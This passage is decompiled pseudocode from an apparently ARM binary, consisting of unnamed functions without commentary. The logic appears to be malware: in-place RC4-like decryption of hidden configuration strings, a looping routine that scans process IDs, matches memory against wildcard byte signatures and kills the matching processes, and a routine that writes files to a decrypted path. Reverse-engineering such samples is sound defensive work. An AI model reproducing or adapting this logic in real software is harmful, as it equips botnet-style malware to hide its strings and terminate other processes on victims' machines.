      if (uVar4 <= uVar24) {
        puVar15 = local_2128;
        uVar22 = 0;
        uVar20 = extraout_r2;
        do {
          uVar21 = 0;
          if (uVar4 != 0) {
            while( true ) {
              uVar19 = (uint)*(byte *)(iVar16 + uVar21);
              if (uVar19 != 0x3f) {
                uVar20 = (uint)(byte)puVar15[uVar21];
              }
              if (uVar19 != 0x3f && uVar20 != uVar19) break;
              uVar21 = uVar21 + 1;
              if (uVar4 == uVar21) goto LAB_00047930;
            }
          }
          if (uVar21 == uVar4) {
LAB_00047930:
            if (0 < (int)(uVar22 + uVar4)) {
              param_2[2] = param_2[2] | 4;
            }
            break;
          }
          uVar22 = uVar22 + 1;
          puVar15 = puVar15 + 1;
        } while (uVar22 <= uVar24 - uVar4);
      }
      iVar18 = iVar18 + 1;
    } while (iVar18 != iVar6);
    if (iVar6 < 1) goto LAB_000479fc;
    iVar18 = 0;
    do {
      if (*(int *)(iVar10 + iVar18 * 4) != 0) {
        thunk_FUN_0005ae1c();
        *(undefined4 *)(iVar10 + iVar18 * 4) = 0;
      }
      iVar18 = iVar18 + 1;
    } while (iVar18 < iVar6);
LAB_00047a04:
    thunk_FUN_0005ae1c(iVar10);
  }
  thunk_FUN_0005ae1c(piVar8);
LAB_00047a14:
  iVar6 = FUN_00061b70(local_2128);
  if (iVar6 != 0) {
    *(undefined1 *)(iVar6 + 1) = 0;
    uVar5 = FUN_000617fc(local_2128);
    FUN_0006191c(param_2 + 0x403,local_2128,uVar5);
  }
  return 0 < (int)uVar24;
}


// ---------------------------------------------------------
// Function: FUN_00047b4c @ 00047b4c
// ---------------------------------------------------------

void FUN_00047b4c(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  byte bVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  bool bVar13;
  undefined8 uVar14;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  DAT_00083208 = FUN_0005d5d4();
  iVar5 = DAT_000867ec;
  if (DAT_00083208 != 0) {
    return;
  }
  if (*(char *)(DAT_000867ec + 0x9e) != '\0') {
    FUN_00039a00(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar5 + 0x9c);
    pbVar11 = *(byte **)(iVar5 + 0x98);
    FUN_00036ed0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar7 = 0;
      bVar8 = 0;
      cVar4 = '\0';
      uVar9 = 1;
      do {
        uVar6 = (uVar9 >> 0x1f | uVar9 << 1) ^ 0xd800a4;
        iVar7 = (iVar7 + 1) % 0x100;
        bVar2 = abStack_128[iVar7];
        bVar8 = bVar2 + bVar8;
        sVar1 = (short)iVar7 + (ushort)bVar8;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar7] = abStack_128[bVar8];
        cVar4 = bVar3 + cVar4;
        abStack_128[bVar8] = bVar2;
        if (-1 < (int)uVar9) {
          uVar6 = uVar9 >> 0x1f | uVar9 << 1;
        }
        uVar12 = uVar12 - 1;
        uVar10 = abStack_128
                 [(uint)abStack_128[(byte)(cVar4 + bVar8)] + (uint)abStack_128[sVar1] & 0xff] ^
                 uVar6;
        uVar9 = uVar10 & 0xff;
        *pbVar11 = *pbVar11 ^ (byte)(uVar9 >> 4) ^ ((byte)(uVar10 << 3) | (byte)(uVar9 >> 5));
        pbVar11 = pbVar11 + 1;
        uVar9 = uVar6;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar5 + 0x9e) = 0;
  }
  iVar5 = FUN_00063010(*(undefined4 *)(iVar5 + 0x98),&DAT_00086230,0x200);
  if (iVar5 == 0) {
    FUN_0005a88c(0);
    FUN_00060528();
    software_interrupt(0);
    do {
      software_interrupt(0);
    } while( true );
  }
  FUN_00061140(&DAT_00083220,0,0x3010);
  FUN_00046f10("1",&DAT_00083220);
  FUN_000461b4();
  do {
    uVar14 = FUN_00062d38();
    iVar5 = (int)((ulonglong)uVar14 >> 0x20);
    bVar13 = DAT_00086848 < (uint)uVar14;
    if ((int)(DAT_0008684c - (iVar5 + (uint)bVar13)) < 0 !=
        (SBORROW4(DAT_0008684c,iVar5) != SBORROW4(DAT_0008684c - iVar5,(uint)bVar13))) {
      FUN_000461b4();
    }
    FUN_000630b0(250000);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00047d04 @ 00047d04
// ---------------------------------------------------------

void FUN_00047d04(void)

{
  if (DAT_00083208 == -1) {
    return;
  }
  FUN_0005dc74();
  DAT_00083208 = 0xffffffff;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00047d2c @ 00047d2c
// ---------------------------------------------------------

void FUN_00047d2c(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  byte bVar9;
  uint extraout_r2;
  char cVar10;
  undefined1 *puVar11;
  int iVar12;
  uint uVar13;
  int iVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  byte *pbVar18;
  uint uVar19;
  int iVar20;
  undefined8 uVar21;
  undefined1 auStack_3248 [8204];
  uint local_123c;
  undefined1 local_1238 [4096];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar12 = (int)DAT_000867f4;
  if (DAT_000867f4 != (int *)0x0) {
    do {
      iVar12 = *(int *)(iVar12 + 4);
      thunk_FUN_0005ae1c();
    } while (iVar12 != 0);
  }
  DAT_000867f4 = (int *)0x0;
  uVar21 = FUN_00062d38();
  iVar12 = DAT_000867ec;
  DAT_00086854 = (undefined4)((ulonglong)uVar21 >> 0x20);
  DAT_00086850 = (undefined4)uVar21;
  if (*(char *)(DAT_000867ec + 0x86) != '\0') {
    FUN_00039a00(auStack_3248);
    uVar19 = (uint)*(ushort *)(iVar12 + 0x84);
    pbVar18 = *(byte **)(iVar12 + 0x80);
    FUN_00036ed0(abStack_238,auStack_3248,0x100);
    if (uVar19 != 0) {
      iVar8 = 0;
      bVar9 = 0;
      cVar10 = '\0';
      uVar4 = 1;
      do {
        uVar15 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar8 = (iVar8 + 1) % 0x100;
        bVar2 = abStack_238[iVar8];
        bVar9 = bVar2 + bVar9;
        sVar1 = (short)iVar8 + (ushort)bVar9;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_238[sVar1];
        abStack_238[iVar8] = abStack_238[bVar9];
        cVar10 = bVar3 + cVar10;
        abStack_238[bVar9] = bVar2;
        if (-1 < (int)uVar4) {
          uVar15 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar19 = uVar19 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar10 + bVar9)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar15;
        uVar17 = uVar4 & 0xff;
        *pbVar18 = *pbVar18 ^ (byte)(uVar17 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar17 >> 5));
        uVar4 = uVar15;
        pbVar18 = pbVar18 + 1;
      } while (uVar19 != 0);
    }
    *(undefined1 *)(iVar12 + 0x86) = 0;
    uVar21 = CONCAT44(DAT_00086854,DAT_00086850);
  }
  DAT_00086854 = (undefined4)((ulonglong)uVar21 >> 0x20);
  DAT_00086850 = (undefined4)uVar21;
  iVar12 = FUN_0005a2d0(*(undefined4 *)(iVar12 + 0x80));
  if (iVar12 == 0) {
    return;
  }
LAB_00047ef4:
  do {
    do {
      iVar8 = FUN_0005a320(iVar12);
      if (iVar8 == 0) {
        FUN_0005a27c(iVar12);
        return;
      }
      pbVar18 = (byte *)(iVar8 + 0x13);
    } while (9 < *pbVar18 - 0x30);
    iVar8 = FUN_00060830(pbVar18);
    iVar5 = FUN_00062f30();
  } while ((iVar8 == iVar5) || (iVar5 = FUN_00062f40(), piVar7 = DAT_000867f4, iVar8 == iVar5));
  for (; piVar7 != (int *)0x0; piVar7 = (int *)piVar7[1]) {
    if (*piVar7 == iVar8) goto LAB_00047ef4;
  }
  FUN_00061140(auStack_3248,0,0x3010);
  FUN_00045ef0(pbVar18,auStack_3248);
  uVar19 = local_123c;
  iVar5 = DAT_000867ec;
  if (0 < (int)local_123c) {
    if (*(char *)(DAT_000867ec + 0x10e) != '\0') {
      FUN_00039a00(abStack_238);
      pbVar18 = *(byte **)(iVar5 + 0x108);
      uVar4 = (uint)*(ushort *)(iVar5 + 0x10c);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar4 != 0) {
        iVar6 = 0;
        bVar9 = 0;
        cVar10 = '\0';
        uVar15 = 1;
        do {
          iVar6 = (iVar6 + 1) % 0x100;
          bVar2 = abStack_128[iVar6];
          bVar9 = bVar2 + bVar9;
          sVar1 = (short)iVar6 + (ushort)bVar9;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar3 = abStack_128[sVar1];
          abStack_128[iVar6] = abStack_128[bVar9];
          cVar10 = bVar3 + cVar10;
          abStack_128[bVar9] = bVar2;
          uVar17 = (uVar15 >> 0x1f | uVar15 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar15) {
            uVar17 = uVar15 >> 0x1f | uVar15 << 1;
          }
          uVar4 = uVar4 - 1;
          uVar15 = (abStack_128
                    [(uint)abStack_128[(byte)(cVar10 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^
                   uVar17) & 0xff;
          *pbVar18 = *pbVar18 ^ (byte)(uVar15 >> 4) ^
                     ((byte)((abStack_128
                              [(uint)abStack_128[(byte)(cVar10 + bVar9)] + (uint)abStack_128[sVar1]
                               & 0xff] ^ uVar17) << 3) | (byte)(uVar15 >> 5));
          pbVar18 = pbVar18 + 1;
          uVar15 = uVar17;
        } while (uVar4 != 0);
      }
      *(undefined1 *)(iVar5 + 0x10e) = 0;
    }
    piVar7 = (int *)FUN_00051c38(*(undefined4 *)(iVar5 + 0x108),&DAT_00014dfa);
    if (piVar7 == (int *)0x0) goto LAB_00047edc;
    iVar5 = piVar7[1];
    if (0 < iVar5) goto code_r0x000480f4;
    goto LAB_00047ec8;
  }
  goto LAB_00047edc;
code_r0x000480f4:
  iVar6 = *piVar7;
  iVar20 = 0;
  while( true ) {
    iVar14 = *(int *)(iVar6 + iVar20 * 4);
    uVar4 = FUN_000617fc(iVar14);
    if (uVar4 <= uVar19) break;
LAB_00048110:
    iVar20 = iVar20 + 1;
    if (iVar20 == iVar5) goto LAB_00048194;
  }
  uVar17 = 0;
  uVar15 = extraout_r2;
  puVar11 = local_1238;
  while( true ) {
    uVar16 = 0;
    if (uVar4 != 0) {
      while( true ) {
        uVar13 = (uint)*(byte *)(iVar14 + uVar16);
        if (uVar13 != 0x3f) {
          uVar15 = (uint)(byte)puVar11[uVar16];
        }
        if (uVar13 != 0x3f && uVar15 != uVar13) break;
        uVar16 = uVar16 + 1;
        if (uVar4 == uVar16) goto LAB_00048104;
      }
    }
    if (uVar16 == uVar4) break;
    uVar17 = uVar17 + 1;
    puVar11 = puVar11 + 1;
    if (uVar19 - uVar4 < uVar17) goto LAB_00048110;
  }
LAB_00048104:
  if ((int)(uVar17 + uVar4) < 1) goto LAB_00048110;
  iVar6 = 0;
  do {
    if (*(int *)(*piVar7 + iVar6 * 4) != 0) {
      thunk_FUN_0005ae1c();
      iVar5 = piVar7[1];
      *(undefined4 *)(*piVar7 + iVar6 * 4) = 0;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 < iVar5);
  if (*piVar7 != 0) {
    thunk_FUN_0005ae1c();
  }
  thunk_FUN_0005ae1c(piVar7);
  FUN_0005dc74(iVar8);
  goto LAB_00047ef4;
LAB_00048194:
  if (0 < iVar5) {
    iVar6 = 0;
    do {
      if (*(int *)(*piVar7 + iVar6 * 4) != 0) {
        thunk_FUN_0005ae1c();
        iVar5 = piVar7[1];
        *(undefined4 *)(*piVar7 + iVar6 * 4) = 0;
      }
      iVar6 = iVar6 + 1;
    } while (iVar6 < iVar5);
  }
LAB_00047ec8:
  if (*piVar7 != 0) {
    thunk_FUN_0005ae1c();
  }
  thunk_FUN_0005ae1c(piVar7);
LAB_00047edc:
  piVar7 = (int *)thunk_FUN_0005b8cc(8);
  *piVar7 = iVar8;
  piVar7[1] = (int)DAT_000867f4;
  DAT_000867f4 = piVar7;
  goto LAB_00047ef4;
}


// ---------------------------------------------------------
// Function: FUN_00048264 @ 00048264
// ---------------------------------------------------------

void FUN_00048264(void)

{
  int iVar1;
  bool bVar2;
  undefined8 uVar3;
  
  DAT_0008320c = FUN_0005d5d4();
  if (DAT_0008320c != 0) {
    return;
  }
  FUN_00047d2c();
  do {
    uVar3 = FUN_00062d38();
    iVar1 = (int)((ulonglong)uVar3 >> 0x20);
    bVar2 = DAT_00086850 < (uint)uVar3;
    if ((int)(DAT_00086854 - (iVar1 + (uint)bVar2)) < 0 !=
        (SBORROW4(DAT_00086854,iVar1) != SBORROW4(DAT_00086854 - iVar1,(uint)bVar2))) {
      FUN_00047d2c();
    }
    FUN_000630b0(250000);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_000482b4 @ 000482b4
// ---------------------------------------------------------

void FUN_000482b4(void)

{
  if (DAT_0008320c == -1) {
    return;
  }
  FUN_0005dc74();
  DAT_0008320c = 0xffffffff;
  return;
}


// ---------------------------------------------------------
// Function: FUN_000482dc @ 000482dc
// ---------------------------------------------------------

void FUN_000482dc(void)

{
  short sVar1;
  byte bVar2;
  uint uVar3;
  uint uVar4;
  undefined4 *puVar5;
  undefined1 *puVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  byte bVar13;
  char *pcVar14;
  undefined4 uVar15;
  char cVar16;
  int iVar17;
  int iVar18;
  byte bVar19;
  bool bVar20;
  uint uVar21;
  ushort *puVar22;
  byte *pbVar23;
  byte *pbVar24;
  uint uVar25;
  byte local_22f0 [4096];
  undefined1 auStack_12f0 [16];
  uint local_12e0;
  undefined1 local_1258 [2];
  undefined2 local_1256;
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x9e) != '\0') {
    FUN_00039a00(local_1258);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x9c);
    pbVar23 = *(byte **)(iVar17 + 0x98);
    FUN_00036ed0(local_22f0,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = local_22f0[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = local_22f0[sVar1];
        local_22f0[iVar12] = local_22f0[bVar13];
        cVar16 = bVar2 + cVar16;
        local_22f0[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar3 = uVar4;
        uVar25 = uVar25 - 1;
        uVar4 = local_22f0
                [(uint)local_22f0[(byte)(cVar16 + bVar13)] + (uint)local_22f0[sVar1] & 0xff] ^ uVar3
        ;
        uVar10 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x9e) = 0;
  }
  iVar12 = FUN_00063010(*(undefined4 *)(iVar17 + 0x98),local_22f0,0xfff);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x9e) == '\0') {
    FUN_00039a00(local_1258);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x9c);
    pbVar23 = *(byte **)(iVar17 + 0x98);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar8 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar8 = (iVar8 + 1) % 0x100;
        bVar19 = abStack_238[iVar8];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar8 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar8] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar3 = uVar4;
        uVar25 = uVar25 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar3;
        uVar10 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x9e) = 1;
  }
  if ((iVar12 - 0x1000U < 0xfffff001) || (local_22f0[iVar12] = 0, local_22f0[0] != 0x2f)) {
    return;
  }
  puVar5 = (undefined4 *)thunk_FUN_0005b8cc(0xc);
  if (puVar5 != (undefined4 *)0x0) {
    *puVar5 = 0;
    puVar5[1] = 0;
    puVar5[2] = 0;
    puVar6 = (undefined1 *)thunk_FUN_0005b8cc(1);
    if (puVar6 != (undefined1 *)0x0) {
      *puVar5 = puVar6;
      *puVar6 = 5;
      puVar5[2] = 1;
    }
  }
  piVar7 = (int *)FUN_00039de0(0x33);
  iVar17 = DAT_000867ec;
  if (piVar7 == (int *)0x0) {
    bVar13 = 0;
  }
  else {
    if (*(char *)(DAT_000867ec + 0x1c6) != '\0') {
      FUN_00039a00(local_1258);
      pbVar23 = *(byte **)(iVar17 + 0x1c0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1c4);
      FUN_00036ed0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar25 = uVar25 - 1;
          uVar10 = uVar3 & 0xff;
          *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar23 = pbVar23 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1c6) = 0;
    }
    FUN_0005e098(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1c0),local_22f0);
    iVar17 = DAT_000867ec;
    if (*(char *)(DAT_000867ec + 0x1c6) == '\0') {
      FUN_00039a00(abStack_238);
      pbVar23 = *(byte **)(iVar17 + 0x1c0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1c4);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar25 = uVar25 - 1;
          uVar10 = uVar3 & 0xff;
          *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar23 = pbVar23 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1c6) = 1;
      if (piVar7[1] < 1) goto LAB_00048974;
LAB_00048738:
      iVar17 = 0;
      bVar19 = 0;
      do {
        pcVar14 = *(char **)(*piVar7 + iVar17 * 4);
        bVar13 = bVar19;
        if ((pcVar14 != (char *)0x0) && (*pcVar14 != '\0')) {
          iVar12 = FUN_0004a794(pcVar14,local_22f0);
          bVar13 = 1;
          if (iVar12 == 0) {
            iVar12 = FUN_0005a914(pcVar14,0x441,0x1a4);
            if (iVar12 == -1) {
              bVar20 = false;
            }
            else {
              iVar8 = FUN_000617fc(local_1258);
              if (iVar8 == 0) {
                bVar20 = true;
              }
              else {
                iVar9 = FUN_00063100(iVar12,local_1258,iVar8);
                bVar20 = iVar9 == iVar8;
              }
              FUN_00062d9c(iVar12);
            }
            bVar13 = bVar20 | bVar19;
          }
        }
        iVar12 = piVar7[1];
        iVar17 = iVar17 + 1;
        bVar19 = bVar13;
      } while (iVar17 < iVar12);
      if (0 < iVar12) {
        iVar17 = 0;
        do {
          if (*(int *)(*piVar7 + iVar17 * 4) != 0) {
            thunk_FUN_0005ae1c();
            iVar12 = piVar7[1];
            *(undefined4 *)(*piVar7 + iVar17 * 4) = 0;
          }
          iVar17 = iVar17 + 1;
        } while (iVar17 < iVar12);
      }
    }
    else {
      if (0 < piVar7[1]) goto LAB_00048738;
LAB_00048974:
      bVar13 = 0;
    }
    if (*piVar7 != 0) {
      thunk_FUN_0005ae1c();
    }
    thunk_FUN_0005ae1c(piVar7);
  }
  FUN_0004a83c(puVar5,&DAT_00012e2b,bVar13);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x1ae) != '\0') {
    FUN_00039a00(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1a8);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1ac);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1ae) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1a8);
  FUN_00039a00(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1ac);
  FUN_00036ed0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1ae) = 1;
  iVar12 = FUN_0004a794(pbVar23,local_22f0);
  iVar17 = DAT_000867ec;
  if (iVar12 == 0) {
    if (*(char *)(DAT_000867ec + 0x1ce) != '\0') {
      FUN_00039a00(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1c8);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1cc);
      FUN_00036ed0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1ce) = 0;
    }
    FUN_0005e098(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1c8),local_22f0);
    iVar17 = DAT_000867ec;
    if (*(char *)(DAT_000867ec + 0x1ce) == '\0') {
      FUN_00039a00(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1c8);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1cc);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1ce) = 1;
    }
    iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
    if (iVar17 == -1) {
      bVar20 = false;
    }
    else {
      iVar12 = FUN_000617fc(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063100(iVar17,local_1258,iVar12);
